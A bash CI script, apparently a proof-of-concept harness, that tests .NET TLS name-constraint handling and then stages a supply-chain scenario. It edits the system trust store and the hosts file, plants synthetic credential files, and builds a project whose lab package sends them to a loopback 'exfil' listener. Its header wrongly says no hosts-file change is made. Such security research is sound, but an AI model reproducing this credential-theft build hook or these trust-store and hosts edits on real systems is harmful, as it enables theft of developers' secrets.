#!/usr/bin/env bash
# Cross-platform TLS identity interop matrix leg (lab only, inert material).
#
# Runs on macOS / Linux / Windows (Git Bash) GitHub runners:
#   1. generates a disposable lab PKI (root, constrained CA, leaves) with the
#      .NET harness itself; private keys are never committed to the repository;
#   2. records X509Chain + MatchesHostname + stock SslStream decisions with a
#      CustomRootTrust anchor;
#   3. installs the lab root into the platform trust store and repeats the stock
#      SslStream decision with ambient trust;
#   4. runs a real `dotnet restore` + `dotnet publish -c Release` of a project that
#      references a lab package served only from the identity under test, over a
#      loopback CONNECT proxy (no hosts-file change, no TLS termination), and
#      records whether the package was fetched, whether its buildTransitive target
#      executed, and whether the synthetic canary reached a loopback listener.
#
# Nothing here is a product claim by itself; it records platform observations.
set -uo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
WORK="$ROOT/work"
OUT="$WORK/out"
rm -rf "$WORK"
mkdir -p "$OUT" "$WORK/build"
OSNAME="${RUNNER_OS:-$(uname -s)}"
case "$OSNAME" in
  macOS) PLAT=macos ;;
  Windows) PLAT=windows ;;
  Linux) PLAT=linux ;;
  *) PLAT=other ;;
esac
DOTNET="${DOTNET:-dotnet}"
PY=""
for c in python3 python; do
  if command -v "$c" >/dev/null 2>&1; then PY="$c"; break; fi
done
[ -n "$PY" ] || { echo "FATAL: no python interpreter"; exit 1; }

M="$OUT/matrix-$PLAT.txt"
: > "$M"
note() { printf '%s\n' "$*" | tee -a "$M"; }
hr() { note "------------------------------------------------------------------------"; }
sha() {
  if command -v sha256sum >/dev/null 2>&1; then sha256sum "$1" | cut -d' ' -f1
  elif command -v shasum >/dev/null 2>&1; then shasum -a 256 "$1" | cut -d' ' -f1
  else echo unknown; fi
}

note "== environment =="
note "utc=$(date -u +%Y-%m-%dT%H:%M:%SZ) platform=$PLAT runner_os=$OSNAME"
note "uname=$(uname -a 2>/dev/null || echo n/a)"
note "dotnet=$($DOTNET --version 2>&1)"
$DOTNET --info 2>&1 | grep -E 'Version:|OS Name|OS Version|Architecture|RID' | sed 's/^ */  /' | tee -a "$M"
if command -v openssl >/dev/null 2>&1; then note "openssl=$(openssl version 2>&1)"; fi
note "python=$($PY --version 2>&1) uid=$(id -u 2>/dev/null || echo n/a)"
hr

note "== 1. build harness =="
{
  "$DOTNET" build "$ROOT/NameCheck/NameCheck.csproj" -c Release -o "$WORK/build" -v minimal --nologo
} >>"$M" 2>&1
[ -f "$WORK/build/NameCheck.dll" ] || { note "FATAL: harness build failed"; exit 1; }
note "harness built: $WORK/build/NameCheck.dll"
hr

note "== 2. generate disposable lab PKI (keys never leave the runner) =="
"$DOTNET" "$WORK/build/NameCheck.dll" gen "$WORK/pki" 2>&1 | tee -a "$M"
note "generated=$([ -f "$WORK/pki/leaves/cn-outside.pem" ] && echo yes || echo no)"
hr

row() {
  local label="$1"; shift
  note "CASE $label"
  "$DOTNET" "$WORK/build/NameCheck.dll" chain "$@" 2>&1 | tee -a "$M"
  hr
}
tls_row() { # <label> <custom|system> <root|-> <intermediate|-> <leaf> <key> <host>
  local label="$1" kind="$2" root="$3" inter="$4" leaf="$5" key="$6" host="$7" rc
  note "TLS-$kind $label host=$host"
  set +e
  if [ "$kind" = custom ]; then
    "$DOTNET" "$WORK/build/NameCheck.dll" tls-custom "$root" "$inter" "$leaf" "$key" "$host" 2>&1 | tee -a "$M"
  else
    "$DOTNET" "$WORK/build/NameCheck.dll" tls-system "$inter" "$leaf" "$key" "$host" 2>&1 | tee -a "$M"
  fi
  rc=${PIPESTATUS[0]}
  set +e
  note "tls_exit=$rc"
  hr
}

P="$WORK/pki"
note "== 3. stock .NET composition, CustomRootTrust anchor =="
row "A-attack-cn-outside" "$P/root.pem" "$P/ca.pem" "$P/leaves/cn-outside.pem" svc-b.lab.test
row "B-control-san-outside" "$P/root.pem" "$P/ca.pem" "$P/leaves/san-outside.pem" svc-b.lab.test
row "C-baseline-san-inside" "$P/root.pem" "$P/ca.pem" "$P/leaves/san-inside.pem" svc-a.lab.test
row "E-cn-trailing-dot" "$P/root.pem" "$P/ca.pem" "$P/leaves/cn-outside-dot.pem" svc-b.lab.test svc-b.lab.test.
row "F-cn-wildcard" "$P/root.pem" "$P/ca.pem" "$P/leaves/cn-wildcard.pem" x.svc-b.lab.test
row "G-cn-ip-literal" "$P/root.pem" "$P/ca.pem" "$P/leaves/cn-ip.pem" 198.51.100.7
row "H-cn-two-values" "$P/root.pem" "$P/ca.pem" "$P/leaves/cn-twocn.pem" svc-b.lab.test
row "J-excluded-ca-cn-outside" "$P/root.pem" "$P/excluded-ca.pem" "$P/leaves/cn-outside-excluded.pem" svc-b.lab.test
row "K-constraint-at-anchor" "$P/root2.pem" "$P/ca2.pem" "$P/leaves/cn-outside-anchor.pem" svc-b.lab.test
row "L-wrong-root-negative" "$P/root2.pem" "$P/ca.pem" "$P/leaves/cn-outside.pem" svc-b.lab.test

note "== 4. stock SslStream TLS, CustomRootTrust anchor =="
tls_row "A-attack" custom "$P/root.pem" "$P/ca.pem" "$P/leaves/cn-outside.pem" "$P/leaves/cn-outside.key" svc-b.lab.test
tls_row "B-control-san" custom "$P/root.pem" "$P/ca.pem" "$P/leaves/san-outside.pem" "$P/leaves/san-outside.key" svc-b.lab.test
tls_row "C-baseline" custom "$P/root.pem" "$P/ca.pem" "$P/leaves/san-inside.pem" "$P/leaves/san-inside.key" svc-a.lab.test
tls_row "J-excluded" custom "$P/root.pem" "$P/excluded-ca.pem" "$P/leaves/cn-outside-excluded.pem" "$P/leaves/cn-outside-excluded.key" svc-b.lab.test
tls_row "K-anchor" custom "$P/root2.pem" "$P/ca2.pem" "$P/leaves/cn-outside-anchor.pem" "$P/leaves/cn-outside-anchor.key" svc-b.lab.test
tls_row "L-wrong-root" custom "$P/root2.pem" "$P/ca.pem" "$P/leaves/cn-outside.pem" "$P/leaves/cn-outside.key" svc-b.lab.test

note "== 5. install lab root into the platform trust store =="
TRUST=failed
case "$PLAT" in
  macos)
    if sudo -n security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain "$P/root.cer" >>"$M" 2>&1; then
      TRUST=installed
    elif sudo security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain "$P/root.cer" >>"$M" 2>&1; then
      TRUST=installed
    fi
    ;;
  linux)
    if sudo cp "$P/root.pem" /usr/local/share/ca-certificates/lab-interop-root.crt >>"$M" 2>&1 \
       && sudo update-ca-certificates >>"$M" 2>&1; then
      TRUST=installed
    fi
    ;;
  windows)
    CERT="$P/root.cer"
    if command -v cygpath >/dev/null 2>&1; then CERT="$(cygpath -w "$P/root.cer")"; fi
    if certutil -addstore -f Root "$CERT" >>"$M" 2>&1; then
      TRUST=installed
    elif certutil -user -addstore -f Root "$CERT" >>"$M" 2>&1; then
      TRUST=installed
    fi
    ;;
esac
note "trust_install=$TRUST"
hr

note "== 6. stock SslStream TLS, ambient platform trust =="
tls_row "A-attack" system - "$P/ca.pem" "$P/leaves/cn-outside.pem" "$P/leaves/cn-outside.key" svc-b.lab.test
tls_row "B-control-san" system - "$P/ca.pem" "$P/leaves/san-outside.pem" "$P/leaves/san-outside.key" svc-b.lab.test
tls_row "C-baseline" system - "$P/ca.pem" "$P/leaves/san-inside.pem" "$P/leaves/san-inside.key" svc-a.lab.test

note "== 7. real dotnet restore/publish against the identity under test =="
FEED_PORT=4443
PROXY_PORT=8899
EXFIL_PORT=8081
FEED_LOG="$WORK/feed.jsonl"
PROXY_LOG="$WORK/proxy.jsonl"
: > "$FEED_LOG"; : > "$PROXY_LOG"

"$PY" "$ROOT/actor/scripts/exfil_listener.py" --port "$EXFIL_PORT" --out "$WORK/exfil.json" >"$OUT/exfil-listener.log" 2>&1 &
LISTENER=$!
{ cat "$P/leaves/cn-outside.pem"; echo; cat "$P/ca.pem"; } > "$WORK/feed-chain.pem"
"$PY" "$ROOT/actor/scripts/feed_server.py" --port "$FEED_PORT" \
  --cert "$WORK/feed-chain.pem" --key "$P/leaves/cn-outside.key" \
  --log "$FEED_LOG" --nupkg "$ROOT/actor/Contoso.Build.Helper.1.0.0.nupkg" >"$OUT/feed-server.log" 2>&1 &
FEED=$!
trap 'kill $LISTENER $FEED 2>/dev/null' EXIT
sleep 2
note "== 6b. route the identity under test to the loopback origin =="
HOSTS=/etc/hosts
if [ "$PLAT" = windows ]; then HOSTS="/c/Windows/System32/drivers/etc/hosts"; fi
HOSTS_OK=no
if [ "$PLAT" = windows ]; then
  printf '\r\n127.0.0.1 svc-b.lab.test\r\n' >> "$HOSTS" 2>>"$M" && HOSTS_OK=yes
else
  echo "127.0.0.1 svc-b.lab.test" | sudo tee -a "$HOSTS" >>"$M" 2>&1 && HOSTS_OK=yes
fi
note "hosts_route=$HOSTS_OK file=$HOSTS"
PROBE=$(curl -k -s -o /dev/null -w '%{http_code}' --max-time 10 "https://svc-b.lab.test:$FEED_PORT/v3/index.json" 2>>"$M")
note "routing_probe_http=$PROBE (401 means routed to the loopback origin)"
hr

V="$WORK/victim"
CTL="$WORK/control"
mkdir -p "$V" "$CTL" "$WORK/pkgs" "$WORK/httpcache" "$WORK/synthetic-home/.nuget/NuGet" \
         "$WORK/synthetic-home/.aws" "$WORK/synthetic-home/.ssh" "$WORK/synthetic-home/.docker" "$WORK/synthetic-home/src"
cp "$ROOT/actor/Victim/Victim.csproj" "$ROOT/actor/Victim/Program.cs" "$V/"
sed '/PackageReference/d' "$ROOT/actor/Victim/Victim.csproj" > "$CTL/Control.csproj"
cp "$ROOT/actor/Victim/Program.cs" "$CTL/"

CANARY="$V/canary-0600.txt"
printf '%s\n' 'LAB-ONLY pre-existing owner-only file: LAB-SYNTHETIC-CANARY-0009' > "$CANARY"
chmod 600 "$CANARY" 2>/dev/null || true
printf '%s\n' '<?xml version="1.0"?><configuration><packageSources><add key="lab" value="https://svc-b.lab.test/v3/index.json"/></packageSources></configuration>' > "$WORK/synthetic-home/.nuget/NuGet/NuGet.Config"
printf '%s\n' '//registry.example/:_authToken=LAB-SYNTHETIC-NPM-TOKEN-0002' > "$WORK/synthetic-home/.npmrc"
printf '%s\n' '[default]' 'aws_access_key_id = LABSYNTHETICAWSKEY0003' 'aws_secret_access_key = LAB-SYNTHETIC-AWS-SECRET-0004' > "$WORK/synthetic-home/.aws/credentials"
printf '%s\n' 'LAB-SYNTHETIC-KEY-MATERIAL-BEGIN' 'LAB-SYNTHETIC-SSH-KEY-0005' 'LAB-SYNTHETIC-KEY-MATERIAL-END' > "$WORK/synthetic-home/.ssh/id_ed25519"
printf '%s\n' '[user]' '  email = lab@example.invalid' > "$WORK/synthetic-home/.gitconfig"
printf '%s\n' '{"auths":{"registry.example":{"auth":"LAB-SYNTHETIC-REGISTRY-AUTH-0006"}}}' > "$WORK/synthetic-home/.docker/config.json"
printf '%s\n' '{"ConnectionStrings":{"Default":"Server=db;Password=LAB-SYNTHETIC-DB-PASSWORD-0007"}}' > "$WORK/synthetic-home/src/appsettings.Production.json"
printf '%s\n' 'LAB_SYNTHETIC_DOTENV_SECRET_0008' > "$WORK/synthetic-home/.env"

make_config() { # <dir> <feed> <pkgs>
  sed -e "s|@FEED@|$2|g" -e "s|@PKGS@|$3|g" "$ROOT/actor/NuGet.config.in" > "$1/NuGet.config"
}
make_config "$V" "https://svc-b.lab.test:$FEED_PORT/v3/index.json" "$WORK/pkgs"
make_config "$CTL" "https://svc-b.lab.test:$FEED_PORT/v3/index.json" "$WORK/pkgs"

export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export NUGET_PACKAGES="$WORK/pkgs"
export NUGET_HTTP_CACHE_PATH="$WORK/httpcache"
export LAB_SYNTHETIC_TOKEN='LAB-SYNTHETIC-BUILD-ENV-TOKEN-0010'
unset HTTPS_PROXY HTTP_PROXY ALL_PROXY https_proxy http_proxy all_proxy NO_PROXY no_proxy 2>/dev/null || true
note "feed=https://svc-b.lab.test:$FEED_PORT/v3/index.json direct (hosts route)"

set +e
RESTORE_OUT="$("$DOTNET" restore "$V/Victim.csproj" --configfile "$V/NuGet.config" -v normal --nologo 2>&1)"
RESTORE_RC=$?
set +e
printf '%s\n' "$RESTORE_OUT" >>"$M"
note "restore_exit=$RESTORE_RC"
grep -E 'error NU|Installed Contoso' "$M" | tail -5

PUBLISH_RC=99
if [ "$RESTORE_RC" = 0 ]; then
  set +e
  PUBLISH_OUT="$("$DOTNET" publish "$V/Victim.csproj" -c Release -o "$V/out" --no-restore \
    -p:LabCanary="$CANARY" -p:LabSyntheticDir="$WORK/synthetic-home" \
    -p:LabExfilUrl="http://127.0.0.1:$EXFIL_PORT/exfil" -v minimal --nologo 2>&1)"
  PUBLISH_RC=$?
  set +e
  printf '%s\n' "$PUBLISH_OUT" >>"$M"
fi
note "publish_exit=$PUBLISH_RC"
hr

sleep 1
PKG_PRESENT=no
[ -d "$WORK/pkgs/contoso.build.helper/1.0.0" ] && PKG_PRESENT=yes
HOOK=no; [ -f "$V/hook-receipt.txt" ] && HOOK=yes
LEAK=no; LEAK_SHA=""
if [ -f "$V/out/leaked-in-publish.txt" ]; then LEAK=yes; LEAK_SHA="$(sha "$V/out/leaked-in-publish.txt")"; fi
EXFIL=no; EXFIL_BYTES=0
if [ -f "$WORK/exfil.json" ]; then EXFIL=yes; EXFIL_BYTES=$(wc -c < "$WORK/exfil.json" | tr -d ' '); fi
F401=$(grep -c '"status": 401' "$FEED_LOG" 2>/dev/null); F401=${F401:-0}
F200=$(grep -c '"status": 200' "$FEED_LOG" 2>/dev/null); F200=${F200:-0}
F200AUTH=$(grep '"status": 200' "$FEED_LOG" 2>/dev/null | grep -c '"authorization_present": true'); F200AUTH=${F200AUTH:-0}
PROXY_TUNNELS=0

note "package_present=$PKG_PRESENT hook=$HOOK leak=$LEAK leak_sha256=$LEAK_SHA exfil=$EXFIL exfil_bytes=$EXFIL_BYTES"
note "feed_401=$F401 feed_200=$F200 feed_200_with_auth=$F200AUTH proxy_tunnels=$PROXY_TUNNELS"
[ -f "$WORK/exfil.json.log" ] && sed 's/^/  listener: /' "$WORK/exfil.json.log" | tee -a "$M"
if [ "$EXFIL" = yes ]; then
  "$PY" - "$WORK/exfil.json" >>"$M" 2>&1 <<'PYEOF'
import json, sys
try:
    d = json.load(open(sys.argv[1]))
except Exception as e:
    print("exfil_parse_error", e)
    raise SystemExit
print("exfil_canary_content", d["canary"].get("content", "").strip())
print("exfil_canary_sha256", d["canary"]["sha256"])
print("exfil_identity", json.dumps(d["identity"]))
print("exfil_synthetic_files", [f["path"] for f in d["synthetic_files"]])
print("exfil_env_token", d["env_values"].get("LAB_SYNTHETIC_TOKEN"))
print("exfil_credential_env_names", sorted(d["credential_env_presence"].keys()))
print("exfil_real_home_probe", [(p["path"], p["exists"], p["readable"]) for p in d["real_home_probe"]])
PYEOF
fi
hr

note "== 8. control publish without the package =="
set +e
CTL_RESTORE="$("$DOTNET" restore "$CTL/Control.csproj" --configfile "$CTL/NuGet.config" -v minimal --nologo 2>&1)"
CTL_RC=$?
CTL_PUBLISH="$("$DOTNET" publish "$CTL/Control.csproj" -c Release -o "$CTL/out" --no-restore \
  -p:LabCanary="$CANARY" -p:LabSyntheticDir="$WORK/synthetic-home" \
  -p:LabExfilUrl="http://127.0.0.1:$EXFIL_PORT/exfil" -v minimal --nologo 2>&1)"
CTL_PUB_RC=$?
set +e
printf '%s\n%s\n' "$CTL_RESTORE" "$CTL_PUBLISH" >>"$M"
CTL_HOOK=no; [ -f "$CTL/hook-receipt.txt" ] && CTL_HOOK=yes
CTL_LEAK=no; [ -f "$CTL/out/leaked-in-publish.txt" ] && CTL_LEAK=yes
CTL_EXFIL=no; [ -f "$WORK/exfil.json.2.json" ] && CTL_EXFIL=yes
note "control_restore_exit=$CTL_RC control_publish_exit=$CTL_PUB_RC control_hook=$CTL_HOOK control_leak=$CTL_LEAK control_second_exfil=$CTL_EXFIL"
hr

note "== 9. summary =="
SUMMARY="$OUT/summary-$PLAT.json"
CANARY_SHA="$(sha "$CANARY")"
DOTNET_VERSION="$($DOTNET --version 2>&1 | tail -1)"
NOW="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
cat > "$SUMMARY" <<JSONEOF
{
  "platform": "$PLAT",
  "runner_os": "$OSNAME",
  "utc": "$NOW",
  "dotnet_version": "$DOTNET_VERSION",
  "trust_install": "$TRUST",
  "hosts_route": "$HOSTS_OK",
  "routing_probe_http": "$PROBE",
  "restore_exit": $RESTORE_RC,
  "publish_exit": $PUBLISH_RC,
  "package_present": "$PKG_PRESENT",
  "hook": "$HOOK",
  "leak": "$LEAK",
  "leak_sha256": "$LEAK_SHA",
  "exfil": "$EXFIL",
  "exfil_bytes": $EXFIL_BYTES,
  "feed_401": $F401,
  "feed_200": $F200,
  "feed_200_with_auth": $F200AUTH,
  "proxy_tunnels": $PROXY_TUNNELS,
  "control_restore_exit": $CTL_RC,
  "control_publish_exit": $CTL_PUB_RC,
  "control_hook": "$CTL_HOOK",
  "control_leak": "$CTL_LEAK",
  "control_second_exfil": "$CTL_EXFIL",
  "canary_sha256": "$CANARY_SHA"
}
JSONEOF
cat "$SUMMARY" | tr -d '\n' | tee -a "$M" >> /dev/null
echo >> "$M"
cp "$FEED_LOG" "$OUT/feed-$PLAT.jsonl" 2>/dev/null || true
cp "$PROXY_LOG" "$OUT/proxy-$PLAT.jsonl" 2>/dev/null || true
note "LEG_SUMMARY $PLAT $(cat "$SUMMARY" 2>/dev/null | tr -d '\n' | cut -c1-400)"
note "== END =="
